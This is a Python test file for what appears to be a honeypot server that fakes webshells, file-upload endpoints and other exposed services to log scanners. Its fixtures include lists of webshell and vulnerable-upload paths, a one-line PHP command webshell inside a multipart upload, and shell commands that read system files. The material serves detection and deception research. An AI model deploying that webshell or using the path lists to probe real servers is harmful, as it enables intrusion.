"""Tests for flux.server."""
from __future__ import annotations

import asyncio
import base64
import hashlib
import json
import os
import pathlib
import re

import aiohttp
import pytest

from flux import server as tbenv


def test_default_webshell_paths_include_azure_wp_checker_anchor():
    """The Azure WP Webshell Checker anchor (hellopress/wp_filemanager.php)
    plus all observed short-named PHPs from the April 2026 burst must match."""
    must_match = [
        "/wp-content/plugins/hellopress/wp_filemanager.php",
        "/hellopress/wp_filemanager.php",
        "/doc.php",
        "/ws80.php",
        "/bthil.php",
        "/xminie.php",
        "/inputs.php",
        "/ioxi-o.php",
        "/8.php",
        "/an.php",
        "/kma.php",
        "/ssh3ll.php",
        "/new4.php",
        "/sf.php",
    ]
    for path in must_match:
        assert tbenv.is_webshell_path(path), f"expected webshell match: {path}"


def test_default_webshell_paths_include_hitlist_cohort():
    """A systematic 'shell-hitlist' scanner cohort probes ~23 short PHP paths at
    root as a single bundle per source IP. All GET, empty body, empty UA — a
    pure reachability check for someone else's planted shell. Every path in
    this bundle must match the webshell handler so the cohort's follow-up
    `?cmd=` lands on the trap instead of a 404."""
    must_match = [
        "/155.php", "/201.php", "/admin.php", "/alls.php", "/biufile.php",
        "/blurbs.php", "/error_log.php", "/footer.php", "/h02ugyh.php",
        "/images.php", "/ingfo.php", "/k.php", "/k2.php", "/mac.php",
        "/ops.php", "/qterm.php", "/red.php", "/ups.php", "/v543.php",
        "/wefile.php", "/x.php", "/xyn.php", "/zoro.php",
    ]
    for path in must_match:
        assert tbenv.is_webshell_path(path), f"expected webshell match: {path}"


def test_default_webshell_paths_include_azure_cohort_misses():
    """A coordinated Azure/Microsoft-hosted scanner cohort probes ~100
    shell-shaped `*.php` filenames as one bundle from each source IP. Most
    of that dictionary already resolves via the hitlist cohort, but a
    handful of paths were consistent 404-not-handled misses that also
    reproduce across independent scanner cohorts (5+ distinct source IPs
    each in a recent 7-day window). `/this_is_a_new_hello_world.php` in
    particular is the single top not-handled path and gets probed far
    beyond this one cohort. All of these must reach the webshell handler
    so the follow-up `?cmd=` lands on the trap instead of a 404."""
    must_match = [
        "/this_is_a_new_hello_world.php",
        "/wp-content/admin.php",
        "/wp-content/index.php",
        "/wp-content/themes/index.php",
        "/wp.php",
        "/wp-load.php",
        "/w.php",
        "/file.php",
        "/2.php",
        "/82.php",
        "/goods.php",
        "/bless.php",
        "/simple.php",
        "/atomlib.php",
    ]
    for path in must_match:
        assert tbenv.is_webshell_path(path), f"expected webshell match: {path}"


def test_default_webshell_paths_include_style_php_family():
    """style.php is a recurring webshell-rename: legitimate WordPress serves
    style.css, never style.php, so any /style.php — at the root or under any of
    the four standard WP directory prefixes — is the scanner's confirmation
    fingerprint. The bare /js/style.php and /wp-style.php variants share the
    same intent."""
    must_match = [
        "/style.php",
        "/wp-style.php",
        "/wp-admin/style.php",
        "/wp-content/style.php",
        "/wp-content/themes/style.php",
        "/wp-includes/style.php",
        "/js/style.php",
    ]
    for path in must_match:
        assert tbenv.is_webshell_path(path), f"expected webshell match: {path}"


def test_style_css_is_not_a_webshell_path():
    """The .css cousin is the legitimate WP file and must stay 404 so we
    don't mistake real-browser fetches for scanner traffic."""
    for path in [
        "/style.css",
        "/wp-content/style.css",
        "/wp-content/themes/twentytwentyfour/style.css",
    ]:
        assert not tbenv.is_webshell_path(path), f"unexpected match: {path}"


def test_webshell_path_is_case_insensitive():
    assert tbenv.is_webshell_path("/WP-Content/Plugins/HelloPress/WP_FILEMANAGER.PHP")


def test_non_webshell_path_does_not_match():
    for path in ["/", "/.env", "/index.html", "/wp-login.php"]:
        assert not tbenv.is_webshell_path(path)


def test_webshell_path_regexes_match_well_known_php_shells():
    """The /.well-known/<name>.php pattern is used as a shell-drop directory
    (writable by the certbot user on many LAMP boxes). Scanners probe a rotating
    set of filenames there."""
    for path in [
        "/.well-known/rk2.php",
        "/.well-known/gecko-litespeed.php",
        "/.well-known/admin.php",
        "/.well-known/error.php",
        "/.well-known/index.php",
        "/.WELL-KNOWN/RK2.PHP",
    ]:
        assert tbenv.is_webshell_path(path), f"expected match: {path}"


def test_webshell_regex_excludes_well_known_acme_challenge():
    """nginx routes /.well-known/acme-challenge/ to the LE webroot, not flux,
    but even if it did hit flux we shouldn't trap on it — legit cert renewals
    would fire the shell dispatch path. The regex only matches <name>.php, not
    subdirectory tokens."""
    assert not tbenv.is_webshell_path("/.well-known/acme-challenge/")
    assert not tbenv.is_webshell_path("/.well-known/acme-challenge/abc123")


def test_webshell_regex_matches_numbered_trash_directories():
    """Numbered /.trash<N>/ and /.tmb/ staging paths are a specific malware
    family's shell-drop convention."""
    for path in [
        "/.trash7206/index.php",
        "/.trash7309/f/",
        "/.trash99/",
        "/.tmb/shell.php",
        "/.tresh/index.php",
        "/.dj/index.php",
        "/.alf/index.php",
        "/.mopj.php",
        "/.info.php",
    ]:
        assert tbenv.is_webshell_path(path), f"expected match: {path}"


def test_webshell_regex_rejects_benign_hidden_dirs():
    """Dot-directories we do NOT want to snag (other canary traps own some of
    these, and legitimate framework paths use others)."""
    for path in [
        "/.env",
        "/.git/HEAD",
        "/.ssh/authorized_keys",
        "/.aws/credentials",
        "/.well-known/openid-configuration",   # standards-defined non-.php
        "/.trash",                              # bare name, no numbered dir
    ]:
        assert not tbenv.is_webshell_path(path), f"unexpected match: {path}"


# --- File-upload trap (KCFinder / jquery.filer / blueimp jQuery-File-Upload) ---

@pytest.mark.parametrize("path,family", [
    # KCFinder — bare + arbitrary webroot prefix variants
    ("/kcfinder/upload.php", "kcfinder"),
    ("/kcfinder/browse.php", "kcfinder"),
    ("/admin/ckeditor/plugins/kcfinder/upload.php", "kcfinder"),
    ("/admin/ckeditor/kcfinder/browse.php", "kcfinder"),
    ("/admin/core/kcfinder/upload.php", "kcfinder"),
    ("/admin/js/kcfinder/upload.php", "kcfinder"),
    ("/app/webroot/kcfinder/upload.php", "kcfinder"),
    ("/app/webroot/js/kcfinder/upload.php", "kcfinder"),
    ("/asset/kcfinder/upload.php", "kcfinder"),
    ("/asset/plugins/kcfinder/browse.php", "kcfinder"),
    ("/assets/kcfinder/browse.php", "kcfinder"),
    ("/assets/js/kcfinder/upload.php", "kcfinder"),
    ("/assets/plugins/kcfinder/upload.php", "kcfinder"),
    ("/ckeditor/kcfinder/upload.php", "kcfinder"),
    ("/components/kcfinder/upload.php", "kcfinder"),
    ("/core/scripts/kcfinder/upload.php", "kcfinder"),
    ("/core/scripts/wysiwyg/kcfinder/upload.php", "kcfinder"),
    ("/js/kcfinder/upload.php", "kcfinder"),
    ("/jquery/kcfinder/upload.php", "kcfinder"),
    ("/plugins/kcfinder/browse.php", "kcfinder"),
    ("/KCFinder/Upload.php", "kcfinder"),  # case-insensitive
    # jquery.filer
    ("/jquery.filer/php/readme.txt", "jquery-filer"),
    ("/jquery.filer/php/upload.php", "jquery-filer"),
    ("/assets/plugins/jquery.filer/php/readme.txt", "jquery-filer"),
    ("/public/assets/plugins/jquery.filer/php/upload.php", "jquery-filer"),
    ("/JQUERY.FILER/PHP/upload.php", "jquery-filer"),
    # Blueimp jQuery-File-Upload
    ("/jquery-file-upload/server/php/", "blueimp-jquery-file-upload"),
    ("/jquery-file-upload/server/php", "blueimp-jquery-file-upload"),
    ("/static/lib/jquery-file-upload/server/php/", "blueimp-jquery-file-upload"),
    ("/assets/global/plugins/jquery-file-upload/server/php/", "blueimp-jquery-file-upload"),
])
def test_is_file_upload_path_matches(path, family):
    assert tbenv.is_file_upload_path(path), f"unexpected miss: {path}"
    assert tbenv._file_upload_family(path) == family


@pytest.mark.parametrize("path", [
    # Looks-like-but-isn't (no leaf file)
    "/kcfinder/",
    "/kcfinder",
    "/jquery.filer/",
    "/jquery.filer/php/",
    # Other static files in the same dirs we don't want to claim
    "/kcfinder/themes/oxygen/style.css",
    "/kcfinder/js/kcfinder.js",
    "/jquery.filer/css/style.css",
    # The webshell trap and the body-RCE trap own these paths
    "/upload.php",
    "/shell.php",
    "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
    # Webapp-form / canary traps own these
    "/login",
    "/.env",
    "/.aws/credentials",
])
def test_is_file_upload_path_rejects(path):
    assert not tbenv.is_file_upload_path(path), f"unexpected match: {path}"


def test_is_file_upload_path_disabled_when_env_off(monkeypatch):
    monkeypatch.setattr(tbenv, "FILE_UPLOAD_ENABLED", False)
    assert not tbenv.is_file_upload_path("/kcfinder/upload.php")
    assert not tbenv.is_file_upload_path("/jquery.filer/php/upload.php")


def test_extract_multipart_parts_pulls_filename_and_php_shell():
    boundary = "----WebKitFormBoundaryABC123"
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="upload[]"; filename="shell.php"\r\n'
        "Content-Type: application/x-php\r\n"
        "\r\n"
        "<?php system($_GET['cmd']); ?>\r\n"
        f"--{boundary}--\r\n"
    ).encode("utf-8")
    names, filenames, content_types, has_php_shell = tbenv.extract_multipart_parts(
        body, f"multipart/form-data; boundary={boundary}", 16,
    )
    assert names == ["upload[]"]
    assert filenames == ["shell.php"]
    assert content_types == ["application/x-php"]
    assert has_php_shell is True


def test_extract_multipart_parts_ignores_empty_filename():
    """A plain text field (no filename=) should land in `names` but not `filenames`."""
    boundary = "BNDRY"
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="csrf_token"\r\n'
        "\r\n"
        "abc123\r\n"
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="file"; filename=""\r\n'
        "Content-Type: application/octet-stream\r\n"
        "\r\n"
        "\r\n"
        f"--{boundary}--\r\n"
    ).encode("utf-8")
    names, filenames, _, has_php_shell = tbenv.extract_multipart_parts(
        body, f"multipart/form-data; boundary={boundary}", 16,
    )
    assert "csrf_token" in names
    assert "file" in names
    assert filenames == []  # empty filename="" doesn't count as an uploaded file
    assert has_php_shell is False


def test_extract_multipart_parts_handles_non_multipart():
    assert tbenv.extract_multipart_parts(b"plain text", "text/plain", 16) == ([], [], [], False)
    assert tbenv.extract_multipart_parts(b"", "multipart/form-data; boundary=x", 16) == ([], [], [], False)


def test_extract_multipart_parts_caps_at_max():
    boundary = "B"
    pieces = []
    for i in range(5):
        pieces.append(
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="f{i}"\r\n'
            "\r\n"
            f"v{i}\r\n"
        )
    pieces.append(f"--{boundary}--\r\n")
    body = "".join(pieces).encode("utf-8")
    names, _, _, _ = tbenv.extract_multipart_parts(
        body, f"multipart/form-data; boundary={boundary}", 2,
    )
    assert names == ["f0", "f1"]


def test_render_kcfinder_browse_html_carries_upload_form():
    html = tbenv.render_kcfinder_browse_html()
    assert b"KCFinder" in html
    assert b'enctype="multipart/form-data"' in html
    assert b'name="upload[]"' in html


def test_render_jquery_filer_readme_has_expected_marker():
    body = tbenv.render_jquery_filer_readme()
    assert b"jQuery.filer" in body
    assert b"php/upload.php" in body


def test_render_jquery_filer_upload_response_emits_json():
    body = tbenv.render_jquery_filer_upload_response(["evil.php", "ok.txt"])
    obj = json.loads(body)
    assert obj["OK"] == 1
    assert {f["name"] for f in obj["files"]} == {"evil.php", "ok.txt"}


def test_render_kcfinder_upload_response_one_line_per_filename():
    body = tbenv.render_kcfinder_upload_response(["a.php", "b.png"])
    lines = body.decode("utf-8").splitlines()
    assert lines == ["/a.php", "/b.png"]


def test_parse_cookies_basic():
    result = tbenv.parse_cookies("sid=abc; cmd=id; _hp_tid=xyz")
    assert result == {"sid": "abc", "cmd": "id", "_hp_tid": "xyz"}


def test_parse_cookies_empty():
    assert tbenv.parse_cookies("") == {}


def test_parse_form_body_urlencoded():
    body = b"cmd=id&x=y&empty="
    result = tbenv.parse_form_body(body, "application/x-www-form-urlencoded")
    assert result == {"cmd": ["id"], "x": ["y"], "empty": [""]}


def test_parse_form_body_ignores_non_form_content_type():
    """JSON body shouldn't be parsed as form data; we want to see it in bodyPreview instead."""
    assert tbenv.parse_form_body(b'{"cmd":"id"}', "application/json") == {}


def test_parse_form_body_treats_missing_content_type_as_form():
    """Many shell clients omit Content-Type entirely."""
    assert tbenv.parse_form_body(b"cmd=id", "") == {"cmd": ["id"]}


def test_parse_form_body_accepts_text_plain():
    """Real FortiOS SSL VPN posts `/remote/logincheck` with
    `Content-Type: text/plain;charset=UTF-8` even though the body is
    form-urlencoded. Credential-stuffer fleets that pretend to be Forti
    scanners copy that shape verbatim, and losing them was silently
    wiping out ~87% of fortigate credential capture."""
    body = b"ajax=1&username=jane.doe&credential=june2026!1"
    assert tbenv.parse_form_body(body, "text/plain;charset=UTF-8") == {
        "ajax": ["1"],
        "username": ["jane.doe"],
        "credential": ["june2026!1"],
    }
    # Case-insensitive on the media-type token too.
    assert tbenv.parse_form_body(b"a=b", "TEXT/PLAIN") == {"a": ["b"]}


def test_extract_fortigate_logincheck_form_text_plain():
    """End-to-end: the fortigate logincheck extractor now returns a
    non-empty username and has_password=True for real FortiOS-shaped
    submissions, not the previous ('', False)."""
    body = b"ajax=1&username=imran.ali&credential=june2026!1"
    ct = "text/plain;charset=UTF-8"
    assert tbenv.extract_fortigate_logincheck_form(body, ct) == (
        "imran.ali", True,
    )


class _FakeHeaders(dict):
    def get(self, key, default=""):  # case-insensitive like HTTPMessage
        for k, v in self.items():
            if k.lower() == key.lower():
                return v
        return default


def test_extract_webshell_command_from_query():
    source, key, cmd = tbenv.extract_webshell_command(
        {"cmd": ["id"]}, {}, {}, _FakeHeaders(),
    )
    assert (source, key, cmd) == ("query", "cmd", "id")


def test_extract_webshell_command_from_form():
    source, key, cmd = tbenv.extract_webshell_command(
        {}, {"command": ["whoami"]}, {}, _FakeHeaders(),
    )
    assert (source, key, cmd) == ("form", "command", "whoami")


def test_extract_webshell_command_prefers_query_over_form():
    """Scanners sometimes set both; query-string is the more common observed channel."""
    source, key, cmd = tbenv.extract_webshell_command(
        {"c": ["from_query"]}, {"c": ["from_form"]}, {}, _FakeHeaders(),
    )
    assert source == "query"
    assert cmd == "from_query"


def test_extract_webshell_command_from_cookie():
    source, key, cmd = tbenv.extract_webshell_command(
        {}, {}, {"cmd": "uname -a"}, _FakeHeaders(),
    )
    assert (source, key, cmd) == ("cookie", "cmd", "uname -a")


def test_extract_webshell_command_from_header():
    headers = _FakeHeaders({"X-Cmd": "id"})
    source, key, cmd = tbenv.extract_webshell_command({}, {}, {}, headers)
    assert source == "header"
    assert cmd == "id"


def test_extract_webshell_command_none():
    source, key, cmd = tbenv.extract_webshell_command({}, {}, {}, _FakeHeaders())
    assert (source, key, cmd) == ("", "", "")


def test_extract_webshell_command_case_variant_param_name():
    """Some shells use uppercase CMD."""
    source, key, cmd = tbenv.extract_webshell_command(
        {"CMD": ["id"]}, {}, {}, _FakeHeaders(),
    )
    assert source == "query"
    assert cmd == "id"


def test_simulate_command_output_id():
    assert "uid=33(www-data)" in tbenv.simulate_command_output("id")


def test_simulate_command_output_whoami():
    assert tbenv.simulate_command_output("whoami").strip() == "www-data"


def test_simulate_command_output_uname():
    out = tbenv.simulate_command_output("uname -a")
    assert "Linux" in out and "GNU/Linux" in out


def test_simulate_command_output_cat_etc_passwd():
    out = tbenv.simulate_command_output("cat /etc/passwd")
    assert "root:x:0:0" in out
    assert "www-data" in out


def test_simulate_command_output_unknown_empty():
    """Unknown commands return empty output rather than an error banner,
    so the response looks like a silently-run command."""
    assert tbenv.simulate_command_output("some_fake_bin --flag") == ""


def test_simulate_command_output_empty_input():
    assert tbenv.simulate_command_output("") == ""


def test_render_webshell_page_includes_form_and_command():
    html = tbenv.render_webshell_page(command="id", output="uid=33")
    assert b"<form" in html
    assert b"name='cmd'" in html
    assert b"id" in html
    assert b"uid=33" in html


def test_render_webshell_page_escapes_html():
    html = tbenv.render_webshell_page(command="<script>alert(1)</script>", output="")
    assert b"<script>" not in html
    assert b"&lt;script&gt;" in html


def test_render_webshell_page_empty_is_still_valid():
    html = tbenv.render_webshell_page()
    assert html.startswith(b"<!doctype html>")
    assert b"File Manager" in html


def test_webshell_disabled_returns_false_even_for_anchor_path(monkeypatch):
    monkeypatch.setattr(tbenv, "WEBSHELL_ENABLED", False)
    assert not tbenv.is_webshell_path(
        "/wp-content/plugins/hellopress/wp_filemanager.php",
    )


# --- End-to-end dispatch tests (gate behavior) ---
#
# Use pytest-aiohttp's aiohttp_client fixture: a real aiohttp server bound to
# a random port in the test event loop, hit with an HTTP client. Mocks the
# Tracebit call at the module level via monkeypatch so tests stay offline.


import pytest_asyncio


async def _fake_issue_credentials(*args, **kwargs):
    """Stand-in for the outbound Tracebit issuance call. Returns the same
    `FAKE_TRACEBIT` envelope the purpose-built test modules already use, so
    a canary value asserted in one module means the same thing here."""
    return FAKE_TRACEBIT


@pytest_asyncio.fixture
async def flux_client(aiohttp_client, monkeypatch, tmp_path):
    """Spin up the real aiohttp app; return a TestClient ready to hit it.
    Routes LOG_PATH to tmp_path so each test gets its own log file.

    The outbound Tracebit call is stubbed here. Without the stub, every
    canary-bearing trap exercised through this fixture reached the live
    Tracebit API with whatever `TRACEBIT_API_KEY` happened to be in the
    ambient environment: `python -m pytest` spent real canary quota on a
    host that had a key, and went red on a host that did not, for reasons
    having nothing to do with the change under test. That made the
    all-green-before-pushing gate unreliable in both directions — a genuine
    regression and a missing env var were indistinguishable.

    It is `issue_credentials`, the HTTP layer, that gets replaced and not
    `_get_or_issue_canary` above it. Stubbing the higher one would also skip
    the per-IP cache and the issuance-failure handling, which are exactly
    what several tests here are checking; replacing only the network call
    leaves all of that running for real. A test that wants a specific
    issuance behaviour (a timeout, a shaped response) still overrides either
    function itself — a later `monkeypatch.setattr` in the test body wins
    over this one.
    """
    monkeypatch.setattr(tbenv, "LOG_PATH", tmp_path / "env-canary.jsonl")
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "issue_credentials", _fake_issue_credentials)
    app = tbenv.create_app()
    client = await aiohttp_client(app)
    client.log_path = tmp_path / "env-canary.jsonl"
    return client


def _log_entries(log_path):
    import json
    return [json.loads(line) for line in log_path.read_text().splitlines()]


async def test_dispatch_serves_webshell_when_host_is_spoofed(flux_client, monkeypatch):
    """Scanner with a spoofed Host header still gets the webshell response —
    flux serves traps regardless of Host."""
    monkeypatch.setattr(tbenv, "WEBSHELL_ENABLED", True)
    resp = await flux_client.get(
        "/wp-content/plugins/hellopress/wp_filemanager.php",
        headers={
            "X-Forwarded-Host": "staging.victim.example",
            "X-Forwarded-For": "203.0.113.7",
            "X-Forwarded-Proto": "https",
        },
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"File Manager" in body
    entries = _log_entries(flux_client.log_path)
    assert len(entries) == 1
    assert entries[0]["result"] == "webshell-probe"
    assert entries[0]["clientIp"] == "203.0.113.7"


async def test_dispatch_webshell_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "WEBSHELL_ENABLED", False)
    resp = await flux_client.get(
        "/wp-content/plugins/hellopress/wp_filemanager.php",
        headers={"X-Forwarded-For": "203.0.113.7"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert len(entries) == 1
    assert entries[0]["result"] == "not-handled"


async def test_dispatch_without_tracebit_api_key_404s_env_and_git(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "")
    monkeypatch.setattr(tbenv, "FAKE_GIT_ENABLED", True)
    for path in ["/.env", "/.git/HEAD", "/.git/config"]:
        resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.8"})
        assert resp.status == 404, f"expected 404 for {path} without API_KEY"


# --- Fingerprint paths ---


def test_is_fingerprint_path_defaults_match_generic_paths():
    """Fingerprinting is on by default for the built-in generic paths."""
    assert tbenv.FINGERPRINT_PATHS_ENABLED, (
        "FINGERPRINT_PATHS_ENABLED should default to True — flux is a honeypot"
    )
    for path in ["/", "/index.html", "/index.php", "/robots.txt", "/sitemap.xml", "/favicon.ico"]:
        assert tbenv.is_fingerprint_path(path), f"expected match: {path}"


def test_is_fingerprint_path_respects_explicit_disable(monkeypatch):
    monkeypatch.setattr(tbenv, "FINGERPRINT_PATHS_ENABLED", False)
    assert not tbenv.is_fingerprint_path("/")
    assert not tbenv.is_fingerprint_path("/index.html")


def test_tarpit_modules_default_on():
    """All fingerprint modules default to on. A user who explicitly disables
    one via env var still wins; the defaults just mean a fresh sensor
    already fingerprints without any extra env tuning."""
    assert tbenv.MOD_COOKIE_ENABLED
    assert tbenv.MOD_ETAG_PROBE_ENABLED
    assert tbenv.MOD_REDIRECT_CHAIN_ENABLED
    assert tbenv.MOD_VARIABLE_DRIP_ENABLED
    assert tbenv.MOD_CONTENT_LENGTH_MISMATCH_ENABLED
    # DNS callback is default-on but is a no-op unless the domain is set.
    assert tbenv.MOD_DNS_CALLBACK_ENABLED


def test_all_trap_families_default_on():
    """Every trap master-switch defaults to on — flux is a honeypot, the
    whole point is to run every trap that's cheap to run. Deployments that
    lack TRACEBIT_API_KEY still 404 the canary-backed traps (/.env,
    /.git/*, canary file table) at dispatch time."""
    assert tbenv.TARPIT_ENABLED
    assert tbenv.FINGERPRINT_PATHS_ENABLED
    assert tbenv.CANARY_TRAPS_ENABLED
    assert tbenv.TRAP_PATH_WALK_ENABLED, (
        "HONEYPOT_TRAP_PATH_WALK_ENABLED should default to True — dredging "
        "dictionaries walk `<layout dir>/<secret file>`, so without the walk "
        "the majority of a sweep 404s on files we already answer at root."
    )
    assert tbenv.PHPINFO_NESTED_ENABLED, (
        "HONEYPOT_PHPINFO_NESTED_ENABLED should default to True — phpinfo "
        "sweeps walk the leaf under hundreds of one-off parents, which the "
        "layout-vocabulary walk cannot cover."
    )
    assert tbenv.CLOUD_IMDS_ENABLED
    assert tbenv.REACT2SHELL_ENABLED
    assert tbenv.CISCO_IOSXE_ENABLED, (
        "HONEYPOT_CISCO_IOSXE_ENABLED should default to True — the IOS XE "
        "WebUI is the fingerprint GET that precedes the WSMA exec, and the "
        "exec is the only request in the chain carrying attacker-authored "
        "content"
    )
    assert tbenv.SOLR_ENABLED, (
        "HONEYPOT_SOLR_ENABLED should default to True — the Solr admin API\n"
        "is the recon fingerprint that precedes the CVE-2019-17558 Velocity\n"
        "RCE, and the `config` POST and `select?wt=velocity` requests are\n"
        "the only ones in the chain carrying attacker-authored content"
    )
    assert tbenv.JENKINS_SCRIPT_ENABLED, (
        "HONEYPOT_JENKINS_SCRIPT_ENABLED should default to True — the Groovy "
        "script console is the unauthenticated-RCE surface scanners POST to, "
        "and the POST body is the only request carrying attacker-authored "
        "content"
    )
    assert tbenv.DJANGO_ENTRYPOINT_ENABLED, (
        "HONEYPOT_DJANGO_ENTRYPOINT_ENABLED should default to True — the "
        "entry-point module is the only place a deployment's project "
        "package name is written down, and it mints no canary, so there "
        "is no per-request cost to opt out of."
    )
    assert tbenv.APP_LOG_ENABLED, (
        "HONEYPOT_APP_LOG_ENABLED should default to True — a credential "
        "dredge asks for error_log / debug.log / access.log / "
        "production.log at the webroot rather than at the framework's "
        "canonical location, and the renderers mint no canary until a "
        "read actually lands, so there is no per-request cost to opt "
        "out of."
    )
    assert tbenv.WP_PLUGIN_README_ENABLED, (
        "HONEYPOT_WP_PLUGIN_README_ENABLED should default to True — the "
        "plugin readme is the version check a version-gated exploit makes "
        "before it fires, so a 404 there costs the request that carries "
        "the payload"
    )
    assert tbenv.TELERIK_RAU_ENABLED, (
        "HONEYPOT_TELERIK_RAU_ENABLED should default to True — the "
        "RadAsyncUpload registration notice is the fingerprint that "
        "decides whether the exploit POSTs its gadget chain at all, and "
        "that POST is the only place the chain can be captured, so an "
        "off-by-default switch forfeits the payload rather than a 404"
    )
    assert tbenv.AIPLATFORM_LOGIN_ENABLED, (
        "HONEYPOT_AIPLATFORM_LOGIN_ENABLED should default to True — the "
        "self-hosted AI/MLOps control planes are probed in one pass with "
        "the analytics surface flux already answers, and answering one "
        "member of that set while 404ing the rest tells the sender the "
        "host does not run them"
    )
    assert tbenv.JAVA_DESCRIPTOR_READ_ENABLED, (
        "HONEYPOT_JAVA_DESCRIPTOR_READ_ENABLED should default to True — the "
        "deployment descriptors under WEB-INF/META-INF are what a scanner "
        "reads to pick its next, version-specific request, and the bypass "
        "spelling that carries most of that traffic rotates its prefix, so "
        "an off-by-default switch leaves the whole family 404ing"
    )
    assert tbenv.VITE_RSC_SOURCEMAP_ENABLED, (
        "HONEYPOT_VITE_RSC_SOURCEMAP_ENABLED should default to True — the "
        "RSC source-map lookup is the same arbitrary read `/@fs/` serves, "
        "asked for in a query parameter, and answering one spelling while "
        "404ing the other is the drift the shared read path exists to stop"
    )
    assert tbenv.WP_OEMBED_ENABLED, (
        "HONEYPOT_WP_OEMBED_ENABLED should default to True — the REST "
        "discovery document names the oembed/1.0 namespace unconditionally, "
        "so a deployment with the index on and this off advertises a "
        "namespace it 404s, which is the drift the namespace guard exists "
        "to prevent."
    )
    assert tbenv.SYSTEM_FILE_READS_ENABLED, (
        "HONEYPOT_SYSTEM_FILE_READS_ENABLED should default to True — the "
        "system-file table is the oracle a read primitive is confirmed "
        "against before it is walked to the credential files, and a "
        "dictionary asks for those names by their own absolute path far "
        "more often than behind the `/@fs/` prefix."
    )
    assert tbenv.FORTIGATE_VPN_ACCEPT_ENABLED, (
        "HONEYPOT_FORTIGATE_VPN_ACCEPT_ENABLED should default to True — a "
        "credential sink that can never succeed records the dictionary and "
        "nothing about what the operator does with a working credential, "
        "and the gate spends no upstream quota."
    )
    assert tbenv.RDWEB_ACCEPT_ENABLED, (
        "HONEYPOT_RDWEB_ACCEPT_ENABLED should default to True — the sink "
        "used to answer every guess with the post-auth resource list, "
        "which records the dictionary and nothing about what the operator "
        "does with a credential that works, and spent an upstream canary "
        "on guesses that failed."
    )
    assert tbenv.LARAVEL_DEBUGBAR_ENABLED, (
        "HONEYPOT_LARAVEL_DEBUGBAR_ENABLED should default to True — only "
        "the op=get step spends a canary, so the listing steps cost "
        "nothing upstream."
    )
    assert tbenv.SQLITE_DB_ENABLED, (
        "HONEYPOT_SQLITE_DB_ENABLED should default to True — the same "
        "dictionary that walks `<base>.<archive ext>` walks "
        "`<base>.db` / `.sqlite` in the same pass, and a database is the "
        "one file that carries the user table and the service credential "
        "together, so answering the archive column while 404ing this one "
        "splits a single sweep across two outcomes."
    )
    assert tbenv.SSRF_RELAY_ENABLED
    assert tbenv.CODE_EXEC_API_ENABLED, (
        "HONEYPOT_CODE_EXEC_API_ENABLED should default to True — it issues "
        "nothing and spends no upstream quota, and these addresses are "
        "probed with the payload in the POST body, which a 404 answers "
        "without ever reading."
    )
    assert tbenv.WP_PLUGIN_UPLOAD_ENABLED, (
        "HONEYPOT_WP_PLUGIN_UPLOAD_ENABLED should default to True — it "
        "issues nothing and spends no upstream quota, and turning it off "
        "puts the plugin upload vectors back on the 404 path while the "
        "sweep gate still answers their landing paths on shape alone, "
        "which is the incoherent pairing the trap exists to remove."
    )
    assert tbenv.CANARY_ECHO_ENABLED, (
        "HONEYPOT_CANARY_ECHO_ENABLED should default to True — it issues "
        "nothing, spends no upstream quota and never alters a response, so "
        "the only thing turning it off buys is not knowing when a credential "
        "this server handed out comes back to it."
    )
    assert tbenv.TOMCAT_MANAGER_ENABLED, (
        "HONEYPOT_TOMCAT_MANAGER_ENABLED should default to True — only the "
        "jmxproxy surface spends a canary, and it goes through the per-IP "
        "cache, so the challenge and credential-capture steps cost nothing "
        "upstream. A 404 on these addresses ends the exchange at the "
        "cheapest possible moment; the 401 is what turns a path probe into "
        "a credential attempt."
    )
    assert tbenv.SOFT404_PROBE_ENABLED, (
        "HONEYPOT_SOFT404_PROBE_ENABLED should default to True — it issues "
        "nothing, spends no upstream quota, reads only the path and changes "
        "no response byte. Off, the one request in a sweep that says whether "
        "the sender validates its baseline is a 404 among 404s."
    )
    assert tbenv.INTERPOLATION_PROBE_ENABLED, (
        "HONEYPOT_INTERPOLATION_PROBE_ENABLED should default to True — it "
        "serves no route, issues nothing, spends no upstream quota and never "
        "alters a response, so turning it off buys nothing except not knowing "
        "that a sender asked this server to evaluate an expression. Those "
        "requests carry no path worth matching, so without the observer they "
        "are indistinguishable from any other 404."
    )
    assert tbenv.WEBHOOK_RECEIVER_ENABLED, (
        "HONEYPOT_WEBHOOK_RECEIVER_ENABLED should default to True — the "
        "acknowledgement contains no canary, so it needs no upstream key, "
        "and a delivery that 404s leaves only a body hash behind."
    )
    assert tbenv.PAYMENT_API_ENABLED, (
        "HONEYPOT_PAYMENT_API_ENABLED should default to True — the "
        "acknowledgement carries no credential, so it spends no upstream "
        "quota and needs no issuing key. A billing write that 404s tells "
        "the sender this host is not misconfigured and ends the exchange; "
        "answering it is the only way to observe what a sender does with "
        "a host that accepted an unauthenticated write."
    )
    assert tbenv.METABASE_SETUP_ENABLED, (
        "HONEYPOT_METABASE_SETUP_ENABLED should default to True — it issues "
        "nothing and spends no upstream quota, and the whole value of the "
        "trap is in a second request that is only ever sent when the "
        "properties read before it returned a token. A 404 on step one "
        "means the payload-bearing POST never arrives."
    )
    assert tbenv.AGENT_BREADCRUMB_ENABLED, (
        "HONEYPOT_AGENT_BREADCRUMB_ENABLED should default to True — without "
        "it the instruction files name no follow-up, and the only thing "
        "that separates a client acting on the prose from a key grepper "
        "is lost. The follow-up dispatch still requires TRACEBIT_API_KEY."
    )
    assert tbenv.JOLOKIA_PROTOCOL_ENABLED, (
        "HONEYPOT_JOLOKIA_PROTOCOL_ENABLED should default to True — the "
        "MBean listing is already served, so leaving the `read` / `exec` "
        "follow-ups off means publishing a tree and 404ing every operation "
        "it names. The agent-fingerprint sweep spends no canary and the "
        "dispatch still requires TRACEBIT_API_KEY."
    )
    assert tbenv.OBSERVABILITY_ENABLED, (
        "HONEYPOT_OBSERVABILITY_ENABLED should default to True — the "
        "surface issues no canary on any branch, so a sweep across it "
